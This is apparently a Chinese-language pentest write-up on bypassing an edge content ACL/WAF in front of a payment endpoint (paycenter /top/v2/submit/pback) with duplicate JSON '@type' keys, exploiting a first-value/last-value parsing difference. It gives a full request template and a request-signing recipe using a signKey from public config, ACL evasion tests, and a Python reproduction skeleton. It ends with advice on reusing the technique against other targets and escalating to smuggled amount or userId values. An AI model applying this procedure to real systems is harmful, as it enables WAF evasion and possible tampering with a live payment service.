# PWS 边缘内容 ACL × JSON 重复键解析差异绕过（paycenter /top/v2/submit/pback）

## 0. 一句话原理

边缘内容 ACL 在匹配黑名单子串前先解 JSON，但只取**同名重复键的首个值**；
应用侧 Jackson 取**末个值**（last-wins）。
于是同一 JSON 对象内写两个 `"@type"`：

```json
"@type":"Object","@type":"java.lang.Object"
```

- ACL 看到 `Object` → 良性，放行；
- Jackson 看到 `java.lang.Object` → 明文黑名单子串到达应用层。

配合**合法的业务签名**，绕过全程表现为「200 + 正常业务响应」，与良性请求逐字段同形，无 403、无拦截页。

> 边界：本条只证明「边缘内容 ACL 可被绕过、被拦子串可送达应用层」。
> 应用侧 Jackson 多态未开启（末值不产生类型/类名错误、无行为差异），因此定级 medium，
> **不得**据此声称 RCE / Fastjson 利用成立。

## 1. 前置条件（缺一即全阴性）

1. **Host 必须是真实 vhost 域名**：`Host: <tenant-vhost>`。裸 IP 直接回 OSS 静态站（SPA/404），不进 APISIX/paycenter。
2. **body 必须是合法 paycenter 签名体**（否则根本到不了「内容 ACL 之外的应用层」判据）：
   ```
   order = [amount, nonceStr, siteCode, <第4位6字节字段>, tid, time, token, type, userId, version]   # 固定数组序，非字典序
   str   = "&".join(f"{k}={p[k]}" for k in order if p[k] 非空) + "&key=" + signKey
   sign  = md5(str)      # 小写 hex
   sKey  = signKey[-4:]  # 随 body 一起提交
   ```
   - 第4位字段名是 6 字节 ASCII（hex `73 6f 75 72 63 65`），原始记录里常被输出侧文本过滤渲染成长短语，**排障以 hex 为准**；值按站点取（本例 `web`）。
   - `time` 必须 10 位秒；`version` 用毫秒戳；`Content-Type: application/json`。
   - `token` 用站点公开的匿名 guest token 即可（无需登录、无需会员会话）。
   - `signKey` 取自该站点公开下发的支付配置（明文桶 / pig4cloud 默认密钥可解的密文件），随构建轮换，**必须现取勿抄**。
3. **直连**：`curl --noproxy '*'` 或 `requests(trust_env=False)`；走 mitm/平台代理会改写或被拦 → 假阴性。
4. 串行、间隔 ≥1.2s。

## 2. 请求模板

```http
POST /top/v2/submit/pback?siteCode=<SC>&currency=CNY&language=zh&platformType=web HTTP/1.1
Host: <tenant-vhost>
Content-Type: application/json
siteCode: <SC>
x-version: 7.6.7

{"amount":"0.01","nonceStr":"<16位随机>","siteCode":"<SC>","<第4位字段>":"web","tid":"<渠道tid>",
 "time":"<10位秒>","token":"<guest token>","type":"3","userId":"<任意userId>","version":<毫秒戳>,
 "sign":"<md5>","sKey":"<signKey末4位>"}
```

> 真实凭据一律脱敏：`token` 用当次现取的 guest token，`signKey` 现取，`sign` 现算。

## 3. 三组判定性实验（同一签名基线、单变量）

| # | 改动 | 期望回显 | 结论 |
|---|---|---|---|
| E0 | 良性基线（原样签名体） | `200` / **367B** / `X-Env-Apisix: 0` + `X-Env-paycenter-payment: 0` / `data.code=318005` + 服务端回填 `createTime` | 应用确实处理了该 body ⇒ 判据基线 |
| E1 | body 末尾加一处明文 `,"@type":"java.lang.Object"` | `403` / **13B** / body `403 forbidden` / **无 x-env** | 被边缘内容 ACL 拦，与业务响应完全隔离 |
| F1 | body 末尾改为重复键 `,"@type":"Object","@type":"java.lang.Object"` | `200` / **367B** / 双 x-env / `code=318005`（与 E0 逐字段同形） | ★绕过成立：明文 `java.lang.Object` 经边缘抵达 paycenter-payment |

**判据口径**：只有 **200 + 367B + 双 `x-env` + `data.code=318005`** 才算「送达应用层」；
`403 / 13B / 无 x-env` 是边缘拦截；`502 / 2123B 模板页` 是另一条类级拦截分支。

## 4. 干扰项排除（同批实测，避免重复踩）

| 变体 | 回显 | 说明 |
|---|---|---|
| `"\u0040typ\u0065":"j\u0061va.l\u0061ng.Object"`（`\u` 转义） | `403` / 13B | ACL **先解码 `\uXXXX` 再匹配** ⇒ 转义不是绕过路径，F1 是解析差异而非编码差异 |
| 明文键 + 转义值 / 键值全转义（raw 无明文 `@type`/`java`） | `403` / 13B | 同上 |
| 值级 `org.springframework...` | `403` / 13B | 值级黑名单分支 |
| 类级 `javax.script.ScriptEngineManager` | `502` / **2123B** 阿里/Squid 模板页、无 x-env | 第二条拦截分支（类级 gadget 名单），与 403/13B 值级分支相区分 |
| UTF-16LE + BOM JSON | 可穿边缘（`200`/150B）但停在 APISIX `312004` | 无 sign 时无独立利用价值，且已被 F1 明文绕过取代 |

## 5. 常见失败原因（按概率）

1. **Host 写成裸 IP / 错误域名** → 回 OSS 静态站，永远看不到 `x-env-paycenter-payment`。
2. 签名串键序错误（用了字典序）或第4位字段名抄错 → `316027`（错签），`316001`（缺 `sign` 整字段）。
3. `time` 用 13 位毫秒 → `312005`；`Content-Type` 不是 `application/json` 或空体 → `312004`（与「未被解析」同档，别误判为路径门）。
4. `version` 传版本号字符串而非毫秒戳 → `316027`。
5. 经过 mitm/平台代理 → TLS 改写、录制不完整，全阴性假结论。
6. 把「403/13B」当成端点不可用：那是边缘 ACL 层，不是业务层，判据要认 `x-env` 头是否存在。

## 6. 复现脚本骨架（python3 + requests）

```python
import hashlib, json, time, uuid, requests

HOST = "<tenant-vhost>"          # ★ 必须真实 vhost，不能是裸 IP
BASE = f"https://<edge-or-origin-ip>"   # socket 只指向目标 IP
SC   = "<siteCode>"
SIGNKEY = "<现取>"               # 每构建轮换，勿抄历史值
TOKEN   = "<现取 guest token>"

sess = requests.Session(); sess.trust_env = False; sess.verify = False

def build(extra):
    p = {"amount": "0.01", "nonceStr": uuid.uuid4().hex[:10], "siteCode": SC,
         "<第4位字段>": "web", "tid": "<渠道tid>", "time": str(int(time.time())),
         "token": TOKEN, "type": "3", "userId": "999999999",
         "version": int(time.time() * 1000)}
    order = ["amount","nonceStr","siteCode","<第4位字段>","tid","time","token","type","userId","version"]
    raw = "&".join(f"{k}={p[k]}" for k in order if p.get(k)) + "&key=" + SIGNKEY
    p["sign"] = hashlib.md5(raw.encode()).hexdigest()
    p["sKey"] = SIGNKEY[-4:]
    return json.dumps({**p, **extra})   # extra 里可注入重复键（需自行拼串，dict 会去重）

H = {"Host": HOST, "Content-Type": "application/json",
     "siteCode": SC, "x-version": "7.6.7"}
URL = f"{BASE}/top/v2/submit/pback?siteCode={SC}&currency=CNY&language=zh&platformType=web"
# 三发：基线 / 明文对照（期望 403/13B）/ 重复键（期望 200/367B）
```

> 注入重复键不能靠 `json.dumps(dict)`（会去重），要在序列化后的 body 末尾手工拼
> `,"@type":"Object","@type":"java.lang.Object"`，再重算/沿用同一条签名基线（本项目实测签名不覆盖该字段）。

## 7. 通用化（换目标怎么用）

- 适用面：任何「边缘/WAF 侧解 JSON 取首值做内容匹配 + 应用侧 Jackson/其它库取末值」的组合。
- 探测套路：先找一个**能稳定穿过边缘拿到业务码**的合法请求作基线，再对同一 body 加一处明文黑名单子串确认被拦（拿到拦截签名：状态码 + 体长度 + 是否有业务 x-env 头），最后换成重复键形态重放。
- 若末值换成业务敏感字段（如 `amount`、`userId`、`role`）而应用取末值，则同一手法可升级为**参数走私**（ACL 校验的版本与业务实际执行的版本不同）——这是本条最有价值的延伸方向，本实例尚未验证。